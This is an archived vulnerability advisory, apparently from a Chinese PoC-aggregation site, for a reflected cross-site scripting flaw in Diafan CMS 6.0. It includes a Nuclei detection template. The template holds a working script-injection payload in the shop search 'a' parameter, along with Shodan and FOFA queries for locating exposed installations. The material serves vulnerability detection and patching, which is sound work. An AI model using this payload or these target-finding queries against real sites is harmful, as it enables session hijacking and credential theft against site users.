---
title: 'diafan-cms-xss: Diafan CMS 6.0 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: diafan
product: diafan
published: '2026-11-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/diafan-cms-xss.yaml
biupoc_url: https://poc.biu.life/ti/8Mx9jcoKnXuGNKtKfKp-43FBnoXSv0o4Nfngvy9SgUuMAKnnx79ec56FScfso1vPfRVVD0EIItYAMFRY9Oldsq8Xz_epZi-zSA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/diafan-cms-xss.yaml
---

# diafan-cms-xss: Diafan CMS 6.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8Mx9jcoKnXuGNKtKfKp-43FBnoXSv0o4Nfngvy9SgUuMAKnnx79ec56FScfso1vPfRVVD0EIItYAMFRY9Oldsq8Xz_epZi-zSA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：diafan
- **收录日期**：2026-11-09
- **PoC 状态**：Public

## 描述

Diafan CMS 6.0 contains a reflected cross-site scripting vulnerability in the shop search functionality. The "a" parameter is not properly sanitized before being reflected in the response, allowing attackers to inject and execute arbitrary JavaScript in the context of a victim's browser.

## PoC

```yaml
id: diafan-cms-xss

info:
  name: Diafan CMS 6.0 - Cross-Site Scripting
  author: kosoyyagent
  severity: medium
  description: |
    Diafan CMS 6.0 contains a reflected cross-site scripting vulnerability in the shop search functionality. The "a" parameter is not properly sanitized before being reflected in the response, allowing attackers to inject and execute arbitrary JavaScript in the context of a victim's browser.
  impact: |
    Successful exploitation lets an attacker run arbitrary JavaScript in a victim's browser session, enabling session hijacking, credential theft, or actions performed as the victim.
  remediation: |
    Apply context-aware HTML output encoding to the "a" search parameter and validate user input before reflecting it into responses.
  reference:
    - https://github.com/diafan/diafan
  classification:
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
    vendor: diafan
    product: diafan
    framework: php
    shodan-query: http.html:"DIAFAN.CMS"
    fofa-query: body="DIAFAN.CMS"
  tags: xss,diafan,cms,reflected,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/shop/?module=shop&action=search&cat_id=0&a=%22%3E%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E&pr1=0&pr2=0'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"><script>alert(document.domain)</script>'
          - 'DIAFAN.CMS'
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e25715621b4998512be14a580f02598dfc353d30c0753e9bb6621dc00e57179a0220375f3783ef7646ed3ec497612361739bae13c0f5e6beeba9a03747f5c598011f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_diafan-cms-xss-diafan-cms-6-0-cross-site-scripting.yaml`](../../pocs/2026/2026_diafan-cms-xss-diafan-cms-6-0-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/diafan-cms-xss.yaml
